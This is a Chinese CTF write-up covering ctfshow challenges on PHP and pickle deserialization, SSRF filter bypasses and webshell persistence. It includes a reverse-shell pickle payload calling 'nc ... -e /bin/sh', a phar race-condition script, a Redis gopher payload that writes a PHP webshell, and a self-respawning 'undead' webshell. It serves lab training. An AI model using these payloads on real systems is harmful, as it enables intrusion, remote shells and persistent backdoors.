# @Last Modified time: 2020-12-05 00:17:08
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

highlight_file(__FILE__);

include('flag.php');
$cs = file_get_contents('php://input');

class ctfshow{
    public $username='xxxxxx';
    public $password='xxxxxx';
    public function __construct($u,$p){
        $this->username=$u;
        $this->password=$p;
    }
    public function login(){
        return $this->username===$this->password;
    }
    public function __toString(){
        return $this->username;
    }
    public function __destruct(){
        global $flag;
        echo $flag;
    }
}
$ctfshowo=@unserialize($cs);
if(preg_match('/ctfshow/', $cs)){
    throw new Exception("Error $ctfshowo",1);
}
```

这里只要不抛错就能得到正常的结果

这边正则没有用模糊匹配(i)的模式，直接大小写绕过即可

```php
<?php
class ctfshow{
    public $username="1";
    public $password="2";
}
$ctfshowo=new ctfshow();
echo serialize($ctfshowo);
//把结果的ctfshow任意改一个字母为大写即可
```

并且这边即使什么都不写也是可以的，必定会`__destruct`，利用PHP**函数名和类名不区分大小写，变量名区分**的特性

```php
<?php

class Ctfshow{
}

$user = new Ctfshow();

echo(serialize($user));

?>
```

### web267

### web275

```php
<?php

highlight_file(__FILE__);

class filter{
    public $filename;
    public $filecontent;
    public $evilfile=false;

    public function __construct($f,$fn){
        $this->filename=$f;
        $this->filecontent=$fn;
    }
    public function checkevil(){
        if(preg_match('/php|\.\./i', $this->filename)){
            $this->evilfile=true;
        }
        if(preg_match('/flag/i', $this->filecontent)){
            $this->evilfile=true;
        }
        return $this->evilfile;
    }
    public function __destruct(){
        if($this->evilfile){
            system('rm '.$this->filename);
        }
    }
}

if(isset($_GET['fn'])){
    $content = file_get_contents('php://input');
    $f = new filter($_GET['fn'],$content);
    if($f->checkevil()===false){
        file_put_contents($_GET['fn'], $content);
        copy($_GET['fn'],md5(mt_rand()).'.txt');
        unlink($_SERVER['DOCUMENT_ROOT'].'/'.$_GET['fn']);
        echo 'work done';
    }

}else{
    echo 'where is flag?';
}
```

感觉是拼接字符串命令执行

**POC1**

```
/?fn=;tac flag.php
```

做完看源码在思考,能不能写一个马进去呢。。

```php
<?php
file_put_contents('shell.php', '<?php @eval($_POST[1]); ?>');
?>
//filename=1.pthml
```

但是最后没写进去，用命令拼接发现是有文件写入权限的，不懂了

然后发现自己犯了个很弱智的错误

这个马还没访问就被删除拿头执行啊。。

### web276

```php
<?php

/*
# -*- coding: utf-8 -*-
# @Author: h1xa
# @Date:   2020-12-08 19:13:36
# @Last Modified by:   h1xa
# @Last Modified time: 2020-12-08 20:08:07
# @email: h1xa@ctfer.com
# @link: https://ctfer.com

*/

highlight_file(__FILE__);

class filter{
    public $filename;
    public $filecontent;
    public $evilfile=false;
    public $admin = false;

    public function __construct($f,$fn){
        $this->filename=$f;
        $this->filecontent=$fn;
    }
    public function checkevil(){
        if(preg_match('/php|\.\./i', $this->filename)){
            $this->evilfile=true;
        }
        if(preg_match('/flag/i', $this->filecontent)){
            $this->evilfile=true;
        }
        return $this->evilfile;
    }
    public function __destruct(){
        if($this->evilfile && $this->admin){
            system('rm '.$this->filename);
        }
    }
}

if(isset($_GET['fn'])){
    $content = file_get_contents('php://input');
    $f = new filter($_GET['fn'],$content);
    if($f->checkevil()===false){
        file_put_contents($_GET['fn'], $content);
        copy($_GET['fn'],md5(mt_rand()).'.txt');
        unlink($_SERVER['DOCUMENT_ROOT'].'/'.$_GET['fn']);
        echo 'work done';
    }

}else{
    echo 'where is flag?';
}
```

增加了一个`admin`的认证

并且这里你拿这个admin没办法的。。

思路是phar反序列化，但是由于源码会删除文件，那么就要用条件竞争来玩一玩了。

```php
<?php
class filter
{
    public $filename = ';cat fl*';
    public $evilfile = true;
    public $admin = true;
}

// 后缀必须为phar
$phar = new Phar("evil.phar");
$phar->startBuffering();
// 设置 stubb, 增加 gif 文件头
$phar->setStub("<?php __HALT_COMPILER(); ?>");
$o = new filter();
/**
 * 将自定义的 meta-data 存入 manifest
 * 这个函数需要在php.ini中修改 phar.readonly 为 Off
 * 否则的话会抛出
 * creating archive "***.phar" disabled by the php.ini setting phar.readonly
 * 异常.
 */
$phar->setMetadata($o);
// 添加需压缩的文件
$phar->addFromString("test.txt", "test");
$phar->stopBuffering();

?>
```

```python
#encoding=gbk
import threading
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

url = "https://3769cb08-d5ff-4f8a-8fda-5eff7c9d5c41.challenge.ctf.show/"
data = open('./evil.phar', 'rb').read()
flag = True
def write():
    requests.post(url+'?fn=evil.phar', data=data,verify=False)
def unserialize():
    global flag
    r = requests.get(url+'?fn=phar://evil.phar',verify=False)
    if 'ctfshow{' in r.text and flag:
        print(r.text)
        flag = False
while flag:
    threading.Thread(target = write).start()
    threading.Thread(target = unserialize).start()
```

脚本是[这位师傅]([ctfshow-web入门-反序列化（web271-web278）_ctfshow web271-CSDN博客](https://blog.csdn.net/Myon5/article/details/143657655))的！

这里跑了半天才跑出来

![image-20250723174915266](./images/11.webp)

### web277

看看源码注释

```html
<!--/backdoor?data= m=base64.b64decode(data) m=pickle.loads(m) -->
```

pickle反序列化来的

简单到不行的pickle

```python
import pickle
import base64
class a:
	def __reduce__(self):
		return (eval,("__import__('os').popen('nc xxxx -e /bin/sh').read()",))
obj = a()
code=pickle.dumps(obj)
print(base64.b64encode(code))
```

直接弹shell，flag就在根目录下(问就是无回显)

### web278

题目提示过滤了os.system

然鹅这和我们并没有任何关系

继续弹

## SSRF(Complete)

### web351

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
?>
```

直接访问提示非本地用户禁止访问，既然是SSRF那就是在URL里输入`127.0.0.1/flag.php`

### web352

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
if(!preg_match('/localhost|127.0.0/')){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?> hacker
```

```
parse_url这个是用来处理URL的，把它解析成各个部分后存储到数组里面
并且要求头为http/https
问题来了它这个正则写的一拓实，没waf一样
```

`flag.php`一如既往的非本地无法访问,直接加个头就行

```
http://127.0.0.1/flag.php
```

### web353

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
if(!preg_match('/localhost|127\.0\.|\。/i', $url)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?> hacker
```

对味

那我要用邪门一点的方式来绕过了

```
http://127.1/flag.php
```

对于形式这样的ip`x.0.0.1`可以直接缩写为`x.1`

同时也可以进制替换

```
127.0.0.0/8是一个环回地址网段，从127.0.0.1 ~ 127.255.255.254都表示localhost
也就是说http://127.1.1.1/flag.php其实也可以的
```

### web354

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
if(!preg_match('/localhost|1|0|。/i', $url)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?>
```

这里主要的数字都waf了

那么可以有下面几种想法:

```
域名指向127
302跳转
DNS-Rebinding
```

- 1. 在自己的域名里添加一条A记录指向`127.0.0.1`
- 2. 在自己的网站页面添加
- 3. 自己去ceye.io注册绑定`127.0.0.1`然后记得前面加r

```
url=http://r.xxxzc8.ceye.io/flag.php
```

### web355

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$host=$x['host'];
if((strlen($host)<=5)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?>
```

将主机名限制到5位以内，那用缩写格式就行

`127.1或者0(其实就是0.0.0.0)`

### web356

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$host=$x['host'];
if((strlen($host)<=3)){
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
}
else{
    die('hacker');
}
}
else{
    die('hacker');
}
?>
```

限制到3位以内，127用不了了0可以

### web357

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if($x['scheme']==='http'||$x['scheme']==='https'){
$ip = gethostbyname($x['host']);
echo '</br>'.$ip.'</br>';
if(!filter_var($ip, FILTER_VALIDATE_IP, FILTER_FLAG_NO_PRIV_RANGE | FILTER_FLAG_NO_RES_RANGE)) {
    die('ip!');
}

echo file_get_contents($_POST['url']);
}
else{
    die('scheme');
}
?>
```

不是很懂。。

```
gethostbyname:成功时返回 IPv4 地址，失败时返回主机名。
filter_var() 函数通过指定的过滤器过滤一个变量。
FILTER_FLAG_IPV4 - 要求值是合法的 IPv4 IP（比如 255.255.255.255）。
FILTER_FLAG_IPV6 - 要求值是合法的 IPv6 IP（比如 2001:0db8:85a3:08d3:1319:8a2e:0370:7334）。
FILTER_FLAG_NO_PRIV_RANGE - 要求值不在 RFC 指定的私有范围 IP 内（比如 192.168.0.1）。
FILTER_FLAG_NO_RES_RANGE - 要求值不在保留的 IP 范围内。该标志接受 IPV4 和 IPV6 值。
```

也就是说这里会验证URL的IP地址不在RFC指定的`私有IP`范围内（比如 192.168.0.1），且要求值不在`保留的IP`范围内。

使用DNS重绑定或者用自己的服务器打302

这里可以用第一个，因为有个快捷的网站

```
https://lock.cmpxchg8b.com/rebinder.html?tdsourcetag=s_pctim_aiomsg
```

可以直接重绑定，你输一个不会触发内网ip验证的就可以，发包三次就可以拿到flag

```
分别是:127.0.0.1 ip!
1.1.1.1（我重绑定的ip
1.1.1.1 flag
```

为什么是三次?我也不知道，调试一下看看好了

但是怪就怪在我自己调是只有爆ip的，出不来。。

### web358

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$x=parse_url($url);
if(preg_match('/^http:\/\/ctf\..*show$/i',$url)){
    echo file_get_contents($url);
}
```

要用`http://ctf`开头`show`结尾

这里利用@

```
在URL中，@符号通常用于在基本认证（Basic Authentication）中，将用户名和密码包含在URL中。这种用法的格式是：
http://username:password@hostname/path
在这个格式中，username:password 是登录所需的凭据，@ 符号用来分隔凭据和主机名。然而，这种做法在现代网络应用中不推荐使用，因为它容易导致安全问题，比如泄露用户凭据。
```

```
POC:
url=http://ctf.com@127.0.0.1/flag.php#show
url=http://ctf.com@127.0.0.1/flag.php?show
```

### web359

```
打无密码的mysql
```

随便输一下转到`check.php`

看到`POST:returl=https://404.chall.ctf.show/&u=admin`

那看来这边可以写马发gopher包了

这里介绍一个工具`gopherus`<https://github.com/tarunkant/Gopherus.git>

![image-20250710143949440](./images/12.webp)

`_`后面的部分记得二次URL编码(因为发送过去时会被编码一次)

写入成功直接连即可

### web360

```php
<?php
error_reporting(0);
highlight_file(__FILE__);
$url=$_POST['url'];
$ch=curl_init($url);
curl_setopt($ch, CURLOPT_HEADER, 0);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
$result=curl_exec($ch);
curl_close($ch);
echo ($result);
?>
```

看似平平无奇，实则暗藏杀机。。

`file://`协议读不出东西

尝试用`dict://`探测一下端口

最后发现redis的端口是开放的

```
gopher://127.0.0.1:6379/_%2A1%0D%0A%248%0D%0Aflushall%0D%0A%2A3%0D%0A%243%0D%0Aset%0D%0A%241%0D%0A1%0D%0A%2431%0D%0A%0A%0A%3C%3Fphp%20%40eval%28%24_POST%5Bcmd%5D%29%3B%3F%3E%0A%0A%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%243%0D%0Adir%0D%0A%2413%0D%0A/var/www/html%0D%0A%2A4%0D%0A%246%0D%0Aconfig%0D%0A%243%0D%0Aset%0D%0A%2410%0D%0Adbfilename%0D%0A%249%0D%0Ashell.php%0D%0A%2A1%0D%0A%244%0D%0Asave%0D%0A%0A
```

记得把`_`后边编码

接着POST一下，这里不知道为什么POST会卡住然后报错504

但是shell.php是存在的，不知道为什么啊。。希望有大佬可以解答一下

最后直接命令执行即可，喜欢蚁剑也可以

## 权限维持

### web670

```
system('echo "<?php eval($_POST[cmd]);?>" >shell.php');
var_dump(getcwd()); =>/var/www/html
```

之后发现无法连上

`cmd=system("tac shell.php");`一看没有内容啊。。

看了下其他师傅的博客感觉我思路错了，这里是用`file_put_contents`来执行

```
cmd=file_put_contents('shell.php','<?php @eval($_POST[cmd]);?>');
在源码里可以看到成功写入
```

但是连不上啊。。后来找了原因发现要在蚁剑里设置忽略https证书

然后check发现把目录清光了。。

草拟吗不死马，来

```php
<?php
    ignore_user_abort(true);
    set_time_limit(0);
    unlink(__FILE__);
    $file = 'shell.php';
    $code = '<?php @eval($_POST[1]);?>';
    while (1) {
        file_put_contents($file, $code);
        usleep(5000);
    }
?>
```

```php
file_put_contents('17.php', '<?php ignore_user_abort(true);set_time_limit(0);unlink(__FILE__);$file = \'shell.php\';$code = \'<?php @eval($_POST[1]);?>\';while (1) {file_put_contents($file, $code);usleep(5000);}?>');
```

解析一下

```
set_time_limit()函数：设置允许脚本运行的时间，单位为秒（如果设置该运行时间，sleep()函数在执行程序时的持续时间将会被忽略掉）
ignore_user_abort()函数：函数设置与客户机断开是否会终止脚本的执行（如果设置为True或者1，则忽略与用户的断开）
unlink(FILE)函数：删除文件（防止文件落地被检测工具查杀）
file_put_contents函数：将一个字符串写入该文件中
usleep函数：延迟执行当前脚本数微秒，即条件竞争
```
